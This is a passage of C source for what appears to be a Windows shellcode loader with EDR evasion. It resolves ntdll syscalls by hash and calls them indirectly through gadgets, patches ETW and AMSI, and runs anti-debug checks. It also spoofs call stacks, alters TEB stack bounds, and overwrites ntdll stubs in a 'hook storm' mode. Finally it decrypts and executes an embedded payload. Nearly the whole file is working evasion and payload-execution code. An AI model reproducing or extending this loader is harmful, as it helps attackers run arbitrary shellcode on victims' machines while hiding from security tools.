    c = resolve_function(g_hNtdll, HashName(NAME_NT_FREE));
    d = resolve_function(g_hNtdll, HashName(NAME_NT_DELAY));
    e = resolve_function(g_hNtdll, HashName(NAME_NT_QPROC));
    f = resolve_function(g_hNtdll, HashName(NAME_NT_SETTHR));
    h = resolve_function(g_hNtdll, HashName(NAME_NT_GETCTX));
    k = resolve_function(g_hNtdll, HashName(NAME_NT_WRITEVM));
    if (!a || !b || !c || !d) return 0;

    if (!resolve_stub_ex(a, &g_SsnAllocate,    &g_GadgetAllocate))    return 0;
    if (!resolve_stub_ex(b, &g_SsnProtect,     &g_GadgetProtect))     return 0;
    if (!resolve_stub_ex(c, &g_SsnFree,        &g_GadgetFree))        return 0;
    if (!resolve_stub_ex(d, &g_SsnDelay,       &g_GadgetDelay))       return 0;
    if (e) resolve_stub_ex(e, &g_SsnQueryProcess,  &g_GadgetQueryProcess);
    if (f) resolve_stub_ex(f, &g_SsnSetThreadInfo, &g_GadgetSetThreadInfo);
    if (h) resolve_stub_ex(h, &g_SsnGetContext,    &g_GadgetGetContext);
    if (k) resolve_stub_ex(k, &g_SsnWriteVm,       &g_GadgetWriteVm);
    {
        ptr t = resolve_function(g_hNtdll, HashName(NAME_NT_TERM));
        if (t) resolve_stub_ex(t, &g_SsnTerm, &g_GadgetTerm);
    }

    g_PoolCount = 1;
    g_Pool[0] = g_GadgetAllocate;
    return 1;
}

static int GateTakeAll(void) {
    if (!GateTake(NAME_NT_ALLOC,   &g_SsnAllocate,    &g_GadgetAllocate, 1))    return 0;
    if (!GateTake(NAME_NT_PROTECT, &g_SsnProtect,     &g_GadgetProtect, 1))     return 0;
    if (!GateTake(NAME_NT_FREE,    &g_SsnFree,        &g_GadgetFree, 1))        return 0;
    if (!GateTake(NAME_NT_DELAY,   &g_SsnDelay,       &g_GadgetDelay, 1))       return 0;
    GateTake(NAME_NT_QPROC,   &g_SsnQueryProcess,  &g_GadgetQueryProcess, 0);
    GateTake(NAME_NT_SETTHR,  &g_SsnSetThreadInfo, &g_GadgetSetThreadInfo, 0);
    GateTake(NAME_NT_GETCTX,  &g_SsnGetContext,    &g_GadgetGetContext, 0);
    GateTake(NAME_NT_WRITEVM, &g_SsnWriteVm,       &g_GadgetWriteVm, 0);
    if (!GateTake(NAME_NT_TERM, &g_SsnTerm, &g_GadgetTerm, 1)) return 0;
    return 1;
}

static int InitSyscalls(void) {
    g_hNtdll = get_module_by_hash(HashName(NAME_NTDLL));
    if (!g_hNtdll) return 0;
    g_hKernel32 = get_module_by_hash(HashName(NAME_KERNEL32));

    if (g_UseStubGate) {
        if (!InitSyscallsStub()) return 0;
        /* the table is not used to resolve here, but the storm needs addresses */
        gate_build(g_hNtdll, &g_Gate);
    } else {
        if (!GateInit()) return 0;
        if (!GateTakeAll()) return 0;
        GateFillPool();
    }

    if (!g_PoolCount) return 0;
    if (!g_RetPoolCount) {
        g_RetPoolCount = CollectRetGadgets(g_hNtdll, g_RetPool, RET_GADGETS, 1);
        if (!g_RetPoolCount)
            g_RetPoolCount = CollectRetGadgets(g_hNtdll, g_RetPool, RET_GADGETS, 0);
        if (!g_RetPoolCount) return 0;
        g_RetGadget = g_RetPool[0];
    }

    TRACE("syscalls ready: %u ntdll gadgets, %u ret gadgets", g_PoolCount, g_RetPoolCount);
    return 1;
}

/*
 * Hook storm: overwrite the first 5 bytes of every indexed stub with a jmp to
 * a thunk that returns 0.  Nothing about the table's RVAs changes, so the
 * model is unaffected; stub readers lose every immediate.  This is the demo
 * switch that separates AnchorGate from Hell's Gate and Halo's Gate.
 */
static void HookStorm(void) {
    ptr thunk = 0, page = 0;
    usize sz = 0x1000;
    ULONG old = 0;
    u32 i, done = 0, bad = 0;

    /* the jmp is rel32: the thunk must live within +-2 GB of ntdll.
       Preferred slots are tried outwards; occupied ones fail and are skipped. */
    {
        static const usize slots[14] = {
            0x08000000, 0x04000000, 0x10000000, 0x02000000,
            0x20000000, 0x28000000, 0x30000000, 0x38000000,
            0x40000000, 0x48000000, 0x50000000, 0x60000000,
            0x68000000, 0x70000000
        };
        int k, got = 0;
        for (k = 0; k < 14 && !got; k++) {
            thunk = (ptr)(((usize)g_hNtdll + slots[k]) & ~(usize)0xFFF);
            if (NT_SUCCESS(NtAllocate(&thunk, &sz, PAGE_EXECUTE_RW, MEM_COMMIT | MEM_RESERVE))) got = 1;
            else {
                thunk = (ptr)(((usize)g_hNtdll - slots[k]) & ~(usize)0xFFF);
                if (NT_SUCCESS(NtAllocate(&thunk, &sz, PAGE_EXECUTE_RW, MEM_COMMIT | MEM_RESERVE))) got = 1;
            }
        }
        if (!got) { TRACE("hook storm: no thunk slot"); return; }
        TRACE("hook storm: thunk at %p", thunk);
    }
    ((u8*)thunk)[0] = 0x31; ((u8*)thunk)[1] = 0xC0; ((u8*)thunk)[2] = 0xC3;
    page = thunk;
    page = page;

    for (i = 0; i < g_Gate.count; i++) {
        u8* p = (u8*)g_Gate.mod + g_Gate.e[i].rva;
        if ((i & 0x7F) == 0) TRACE("hook storm: %u/%u", i, g_Gate.count);
        ptr addr = (ptr)((usize)p & ~(usize)0xFFF);
        usize len = ((usize)p & 0xFFF) + 5;
        if (len > 0x1000) len = 0x2000;   /* jmp straddles a page boundary */
        {
            NTSTATUS st = NtProtect(&addr, &len, PAGE_EXECUTE_RW, &old);
            if (!NT_SUCCESS(st)) { bad++; if (bad < 4) TRACE("hook storm: protect 0x%x rva %x", (unsigned)st, g_Gate.e[i].rva); continue; }
        }
        p[0] = 0xE9;
        {
            i64 rel = (i64)(usize)thunk - (i64)(usize)(p + 5);
            p[1] = (u8)rel; p[2] = (u8)(rel >> 8);
            p[3] = (u8)(rel >> 16); p[4] = (u8)(rel >> 24);
        }
        if (p[0] != 0xE9) bad++;
        /* restore skipped */
        done++;
    }
    {
        u32 seen = 0;
        for (i = 0; i < g_Gate.count; i++)
            if (((u8*)g_Gate.mod)[g_Gate.e[i].rva] == 0xE9) seen++;
        TRACE("hook storm: %u written, %u visible after loop", done, seen);
        g_StormDone = seen;
    }
}

/*
 * Returns:
 *   1  — EnableUserShadowStack confirmed SET; use CET-safe path.
 *   0  — EnableUserShadowStack confirmed CLEAR; spoof is safe.
 *  -1  — Policy state unknown (API absent or query failed); err on the
 *         side of safety and use the CET-safe path anyway.
 */
static int ShadowStackLikely(void) {
    ptr fn = g_hKernel32 ? resolve_function(g_hKernel32, HashName(NAME_MITPOLICY)) : 0;
    u32 policy = 0;
    BOOL ok;
    if (!fn) return -1;  /* API absent: state unknown */
    /*
     * GetProcessMitigationPolicy(HANDLE, PROCESS_MITIGATION_POLICY, PVOID, SIZE_T)
     * Fourth argument is SIZE_T, not DWORD — use usize.
     *
     * ProcessUserShadowStackPolicy = 15.  Available on Windows 10 2004+ (Build 19041).
     * The output struct is a DWORD of flags: bit 0 = EnableUserShadowStack.
     */
    {
        typedef BOOL (*fn_gpmp)(ptr, DWORD, ptr, usize);
        ok = ((fn_gpmp)fn)((ptr)(usize)-1,
                           PROCESS_MITIGATION_USS_POLICY_ID,
                           &policy, (usize)sizeof(policy));
    }
    if (!ok) return -1;  /* query failed: state unknown */
    return (policy & 1u) ? 1 : 0;
}

int ExecuteShellcode(u8* encShellcode, usize encLen) {
    DECOY decoys[DECOY_COUNT];
    FAKE_STACK fs;
    u8* payload = 0;
    usize payloadLen = 0;
    u64 savedBase = 0, savedLimit = 0;
    int result = 0;
    int tebPatched = 0;

    ZeroBuf((volatile u8*)decoys, sizeof(decoys));
    ZeroBuf((volatile u8*)&fs, sizeof(fs));

    /* — Initialisation — */
    TRACE("initialising");
    if (!InitSyscalls()) { TRACE("init failed"); return LOADER_EINIT; }
    if (g_HookStorm) {
        HookStorm();
        if (g_StormOnly) return (int)(g_StormDone & 0xFF);
        if (g_UseStubGate) {
            if (!InitSyscallsStub()) { TRACE("stub resolver failed after hook storm"); return LOADER_EINIT; }
        } else {
            if (!GateInit()) {
                TRACE("gate rebuild after hook storm failed");
                return LOADER_EINIT;
            }
            GateFillPool();
            if (!GateTakeAll()) { TRACE("gate re-take failed"); return LOADER_EINIT; }
        }
    }
    if (g_GateReport) { GateReport(); return g_GadgetWriteFile ? 0 : 77; }

    {
        int cet = ShadowStackLikely();
        if (cet != 0) {
            g_NoSpoof = 1;
            if (cet > 0)
                TRACE("shadow stack detected, using CET-safe entry");
            else
                TRACE("shadow stack state unknown, using CET-safe entry");
        }
    }

    {
        u64 seed = GetTickCountQuad() ^ ReadTsc() ^ (u64)(usize)encShellcode;
        seed ^= seed >> 33;
        seed *= 0xFF51AFD7ED558CCDull;
        seed ^= seed >> 33;
        RngSeed(seed);
    }

    if (!g_NoPatch) {
#if ENABLE_ETW_PATCH
        PatchEtw();
#endif
#if ENABLE_AMSI_PATCH
        PatchAmsi();
#endif
    }

    /* — Validation — */
    if (!g_Quiet) {
        TRACE("anti-debug checks");
        if (!IsSafeToExecute()) { TRACE("not safe"); result = LOADER_EUNSAFE; goto cleanup; }
    }

#if ALLOW_DECOYS
    CreateDecoys(decoys, encLen, encShellcode, encLen);
#endif

    /* — Configuration / decryption — */
    if (!DecryptPayload(encShellcode, encLen, g_PayloadArea, sizeof(g_PayloadArea), &payloadLen)) {
        TRACE("decryption failed");
        result = LOADER_EPAYLOAD;
        goto cleanup;
    }
    payload = g_PayloadArea;
    TRACE("payload staged (%llu bytes)", (unsigned long long)payloadLen);

    ZeroBuf((volatile u8*)encShellcode, encLen);

    if (!BuildFakeStack(&fs)) { TRACE("fake stack failed"); result = LOADER_ESTACK; goto cleanup; }
    TRACE("fake stack at %p (%llu bytes)", fs.rsp, (unsigned long long)fs.size);

    {
        ptr  b = g_PayloadArea;
        usize s = sizeof(g_PayloadArea);
        ULONG old = 0;
        if (!NT_SUCCESS(NtProtect(&b, &s, PAGE_EXECUTE_READ, &old))) {
            TRACE("NtProtect on the payload failed");
            result = LOADER_EPROT;
            goto cleanup;
        }
    }

    ApplyTebStack(&fs, &savedBase, &savedLimit);
    tebPatched = 1;

    /* — Execution — */
    TRACE("running the payload");
    g_ScReturn = 0;
    CallShellcodeFakeStack(payload, fs.rsp);
    TRACE("payload returned rax=%p", (ptr)g_ScReturn);
    if (g_RetPayload && result == LOADER_OK) result = (int)(u32)g_ScReturn;

cleanup:
    /* — Cleanup — */
    if (tebPatched) RestoreTebStack(savedBase, savedLimit);

    {
        int clean = RevertPatches();
        if (clean) {
            TRACE("patch revert: %d record(s) failed to restore", clean);
            if (result == LOADER_OK) result = LOADER_ECLEAN;
        }
    }

    g_RealRsp = 0;
    g_RetGadget = 0;

    if (fs.region) {
        ZeroBuf((volatile u8*)fs.region, fs.size);
        if (!fs.inImage) NtFree(fs.region);
    }
#if ALLOW_DECOYS
    FreeDecoys(decoys);
#else
    (void)decoys;
#endif
    if (payload) {
        ptr  b = g_PayloadArea;
        usize sz = sizeof(g_PayloadArea);
        ULONG old = 0;
        NtProtect(&b, &sz, PAGE_READWRITE, &old);
        ZeroBuf((volatile u8*)payload, payloadLen);
    }
    return result;
}

/* ================================================================== */
/* 20. Entry point                                                      */
/* ================================================================== */

/* Set the logger up from the export table before anything else: this path
 * never touches a stub, so it also works after a hook storm. */
static void InitLog(void) {
    ptr t;
    MY_PEB* peb;
    g_hNtdll    = get_module_by_hash(HashName(NAME_NTDLL));
    g_hKernel32 = get_module_by_hash(HashName(NAME_KERNEL32));
    {
        ptr fn = g_hKernel32 ? resolve_function(g_hKernel32, HashName(NAME_STDHANDLE)) : 0;
        if (fn) { typedef ptr (*fn_gsh)(DWORD); g_StdErr = ((fn_gsh)fn)((DWORD)-12); }
    }
    peb = (MY_PEB*)get_peb();
    if (!g_StdErr && peb && peb->ProcessParameters)
        g_StdErr = *(ptr*)((u8*)peb->ProcessParameters + 0x30);
    t = g_hNtdll ? resolve_function(g_hNtdll, HashName(NAME_NT_WRITEFILE)) : 0;
    if (t) resolve_stub_ex(t, &g_SsnWriteFile, &g_GadgetWriteFile);
    g_LogOn = 1;
}

void LoaderMain(void) {
    int result = LOADER_OK;
    g_hNtdll    = get_module_by_hash(HashName(NAME_NTDLL));
    g_hKernel32 = get_module_by_hash(HashName(NAME_KERNEL32));
    InitLog();

    IgnoreCtrlC();

    if (CommandLineHas("--no-spoof")) g_NoSpoof = 1;
    if (CommandLineHas("--gate-stub")) g_UseStubGate = 1;
    if (CommandLineHas("--no-probe")) g_NoProbe = 1;
    if (CommandLineHas("--hook-storm")) g_HookStorm = 1;
    if (CommandLineHas("--gate-report")) g_GateReport = 1;
    if (CommandLineHas("--storm-only")) g_StormOnly = 1;
    if (CommandLineHas("--ret")) g_RetPayload = 1;
    if (CommandLineHas("--no-patch")) g_NoPatch = 1;
    if (CommandLineHas("--quiet")) { g_NoPatch = 1; g_Quiet = 1; }

    if (CommandLineHas("--detach") && !CommandLineHas("--payload")) {
        if (SpawnDetachedChild()) {
            TRACE("detached child spawned");
            goto done;
        }
        TRACE("spawn failed, running here");
    }

    result = ExecuteShellcode(encrypted_shellcode, encrypted_shellcode_len);

done:
    TRACE("exit code %d", result);
#ifdef LOADER_NO_CRT
    if (g_GadgetTerm) {
        /* Already resolved before any hook storm; re-reading the stub here
         * would fail on a hooked ntdll.  g_RetGadget was zeroed in cleanup,
         * so force the plain-call path. */
        g_NoSpoof = 1;
        DoSyscall6(g_SsnTerm, g_GadgetTerm,
                   (ULONG64)(usize)-1, (ULONG64)(u32)result, 0, 0, 0, 0);
    }
    __builtin_trap();
#else
    (void)result;
#endif
}

#ifdef LOADER_NO_CRT
__asm__(
    ".text\n"
    ".globl mainCRTStartup\n"
    ".intel_syntax noprefix\n"
    "mainCRTStartup:\n"
    "    and  rsp, -16\n"
    "    sub  rsp, 0x20\n"
    "    call LoaderMain\n"
    "    ud2\n"
    ".att_syntax\n"
);
#else
int main(void) {
    LoaderMain();
    return 0;
}
#endif

/* encrypted_shellcode[] and encrypted_shellcode_len are defined in payload.c.
 * Use tools/encrypt_shellcode.py to generate a new payload.c from a .bin. */
